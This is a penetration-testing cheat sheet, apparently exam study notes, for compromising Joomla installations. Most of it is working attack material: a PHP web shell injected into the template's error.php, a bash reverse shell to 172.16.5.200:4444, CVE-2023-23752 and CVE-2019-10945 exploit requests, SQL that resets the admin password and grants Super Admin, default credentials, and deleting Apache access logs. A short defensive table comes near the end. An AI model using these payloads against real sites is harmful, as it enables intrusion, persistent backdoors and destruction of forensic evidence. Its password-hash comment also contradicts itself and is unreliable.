# 🟢 Joomla
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

> [!TLDR]
> **WHEN:** Target is identified as a Joomla installation (commonly versions 3.x or 4.x).
>
> **FLOW:** ENUMERATE (DroopeScan) → BRUTE FORCE / EXPLOIT CVE → TEMPLATE INJECTION / DB MANIPULATION → RCE
>
> **PRIMARY CHECKS:** `/administrator/`, `droopescan`, `configuration.php`, Template `error.php`, CVE-2023-23752
>
> **GOAL:** Achieve Remote Code Execution (RCE) via administrative template manipulation, exploit core information disclosure/directory traversal vulnerabilities, or manipulate the database to create backdoor accounts.

---

## 🎯 OBJECTIVE

Systematically compromise Joomla installations by leveraging its unique architecture. Unlike WordPress, Joomla exploitation heavily favors administrative template manipulation (e.g., injecting PHP into `error.php`), abusing core directory traversal flaws, or extracting database credentials to forge administrative sessions.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive Joomla Enumeration (DroopeScan)
droopescan scan joomla --url http://target.com --threads 10

# Alternative: JoomlaScan (Legacy Python 2.7)
python2.7 joomlascan.py -u http://target.com
```

## Manual

### Fingerprinting & Version Detection

```bash
# 1. Meta Generator Tag
curl -s http://target.com | grep -i "joomla"

# 2. README.txt Version Check
curl -s http://target.com/README.txt | head -n 10

# 3. XML Manifest (Most Accurate)
curl -s http://target.com/administrator/manifests/files/joomla.xml | grep -oP '<version>\K[^<]+'

# 4. Robots.txt Analysis
curl -s http://target.com/robots.txt | grep -i "administrator\|components\|plugins"
```

> [!CHECK]  
> **Look for:**
> - Default templates: `protostar` (Joomla 3.x) or `cassiopeia` (Joomla 4.x).
> - Exposed directories: `/administrator/`, `/components/`, `/plugins/`.
> - Information Disclosure: Joomla 4.0.0 - 4.2.7 is vulnerable to unauthenticated API data leaks (CVE-2023-23752).

---

# 🧭 02 — DECISION TREE

```text
                     JOOMLA IDENTIFIED
                          │
                          ▼
                 Enumerate Version & Components
                 (droopescan / manual checks)
                          │
                          ▼
                 Unauthenticated Info Disclosure?
                 (CVE-2023-23752: Joomla 4.0-4.2.7)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Extract DB Creds  Test Default/Weak Creds
              via API           (admin:admin, etc.)
                    │           │
                    └─────┬─────┘
                          ▼
                 Gain Admin Panel Access?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Template Injection  Exploit Core CVEs
              (error.php RCE)     (e.g., CVE-2019-10945)
                    │           │
                    ▼           ▼
              Execute Commands  Read configuration.php
                    │           │
                    └─────┬─────┘
                          ▼
                 Verify RCE / Cleanup
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Template Manipulation (Primary RCE)

> [!WHEN]  
> You have valid administrator credentials and need reliable, stealthy RCE.

### EXPLOIT
1. **Navigate to Admin Panel:** `http://target.com/administrator/`
2. **Go to Templates:** Extensions → Templates → Templates (or Site Templates).
3. **Select Active Template:** Click on `Protostar Details and Files` (or `Cassiopeia`).
4. **Edit `error.php`:** Open `error.php` in the built-in editor.
5. **Inject Payload:** Add the following at the very top of the file:
   ```php
   <?php
   if (isset($_GET['cmd'])) {
       echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
       exit();
   }
   ?>
   ```
6. **Save** the file.

### EXECUTE
```bash
# Test command execution
curl -s "http://target.com/templates/protostar/error.php?cmd=id"

# Upgrade to Reverse Shell
curl -s "http://target.com/templates/protostar/error.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/172.16.5.200/4444+0>%261'"
```

---

## Attack Vector 2 — Core Vulnerabilities (Unauthenticated/Low-Priv)

> [!WHEN]  
> Admin access is unavailable, but the version matches a known CVE.

### EXPLOIT (CVE-2023-23752: Information Disclosure)
*Affects Joomla 4.0.0 through 4.2.7. Leaks database credentials unauthenticated.*
```bash
# Extract configuration via public API
curl -s "http://target.com/api/index.php/v1/config/application?public=true" | jq '.data.attributes'

# Look for: "user", "password", "host", "db"
```

### EXPLOIT (CVE-2019-10945: Authenticated Directory Traversal)
*Affects Joomla 1.5.0 through 3.9.4. Requires admin access.*
```bash
# Read configuration.php via traversal
curl -b cookies.txt "http://target.com/administrator/index.php?option=com_templates&task=template.edit&id=506&file=..%2f..%2f..%2fconfiguration.php"
```

---

## Attack Vector 3 — Database Exploitation & Backdoor Creation

> [!WHEN]  
> You have extracted `configuration.php` credentials (via Vector 2 or LFI) but cannot log into the admin panel.

### EXPLOIT
```bash
# 1. Connect to the database
mysql -h localhost -u <db_user> -p'<db_password>' <db_name>

# 2. Create a new Super Administrator user (Password: 'backdoor123')
# Note: Hash is MD5 of 'backdoor123' + salt. For simplicity, we can reset an existing admin's password.
UPDATE jos_users SET password = 'd2064d358136996bd22421584a7cb33e:trd7TvKHx6dMeoMmBVxYmg0vuXEA4199' WHERE username = 'admin';
# (The above hash is for 'secret' with a known salt, or use a known good hash from another Joomla install)

# 3. Ensure the user has Super Administrator privileges (group_id = 8)
INSERT INTO jos_user_usergroup_map (user_id, group_id) 
SELECT id, 8 FROM jos_users WHERE username = 'admin' 
ON DUPLICATE KEY UPDATE group_id = 8;
```
*💡 Pro-Tip: If you can't generate the hash, just use the Template Injection method to read `configuration.php` directly, then use those DB creds to log into phpMyAdmin or the MySQL CLI.*

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify Template RCE
curl -s "http://target.com/templates/protostar/error.php?cmd=whoami"
# Expected: www-data

# Verify DB Backdoor
# Attempt to log into /administrator/ with the new credentials
```

> [!SUCCESS]  
> Commands execute as the web server user, or administrative dashboard access is confirmed.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Joomla tracks template modifications. Leaving web shells is a major forensic artifact.

### Action
```bash
# 1. Restore original template file via Admin Panel or CLI
# 2. Remove any backdoor database users:
mysql -e "DELETE FROM jos_users WHERE username = 'backdoor';"
mysql -e "DELETE FROM jos_user_usergroup_map WHERE user_id = (SELECT id FROM jos_users WHERE username = 'backdoor');"

# 3. Clear exploitation logs (if accessible)
rm -f /var/log/apache2/access.log
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
JOOMLA ATTACK CHAIN
│
├── 1. Enumerate: droopescan, check /administrator/manifests/files/joomla.xml
├── 2. Version Check: Is it 4.0.0 - 4.2.7? → CVE-2023-23752 (Unauth DB leak)
├── 3. Access: Brute force (admin:admin) or use leaked DB creds
├── 4. RCE: Extensions → Templates → Protostar → error.php → Inject PHP
├── 5. Execute: curl "http://target/templates/protostar/error.php?cmd=id"
└── 6. Cleanup: Restore error.php, remove DB backdoors
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Joomla Enum | `droopescan scan joomla --url http://target.com` |
| Version Check | `curl -s http://target/administrator/manifests/files/joomla.xml \| grep version` |
| CVE-2023-23752 | `curl -s "http://target/api/index.php/v1/config/application?public=true" \| jq` |
| Template RCE | `<?php if(isset($_GET['cmd'])){ echo "<pre>".shell_exec($_GET['cmd'])."</pre>"; exit(); } ?>` |
| DB Reset Admin PW | `UPDATE jos_users SET password = 'd2064d358136996bd22421584a7cb33e:trd7TvKHx6dMeoMmBVxYmg0vuXEA4199' WHERE username = 'admin';` |
| DB Grant Super Admin | `INSERT INTO jos_user_usergroup_map (user_id, group_id) VALUES ((SELECT id FROM jos_users WHERE username='admin'), 8);` |
| Default Creds | `admin:admin`, `administrator:password`, `admin:joomla` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Template Injection | File integrity monitoring (FIM) alerts on `error.php` or `index.php` modifications | Restrict template editing to specific Super Admin roles; Disable "PHP Version Check" plugin if it causes errors, but keep core updated. |
| CVE-2023-23752 | Unauthenticated requests to `/api/index.php/v1/config/` | **Patch immediately** to Joomla 4.2.8+; restrict API access via WAF. |
| Brute Force | High volume of `POST /administrator/index.php` requests | Implement account lockout policies; enforce strong passwords; use 2FA. |
| DB Manipulation | Unexpected `INSERT`/`UPDATE` queries on `jos_users` or `jos_user_usergroup_map` | Restrict database user privileges; monitor DB query logs for privilege escalation attempts. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Joomla's Achilles' heel is its own administrative convenience.** The built-in template editor is a double-edged sword: it allows easy customization but provides a direct, authenticated path to RCE if an attacker gains admin access. Always check for unauthenticated API leaks (CVE-2023-23752) on Joomla 4.x instances first, as it bypasses the need for brute-forcing entirely.

> [!TLDR]  
> **1. Enumerate Version → 2. Check for CVE-2023-23752 (Joomla 4.x) → 3. Gain Admin Access → 4. Inject PHP into Template `error.php` → 5. Execute → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

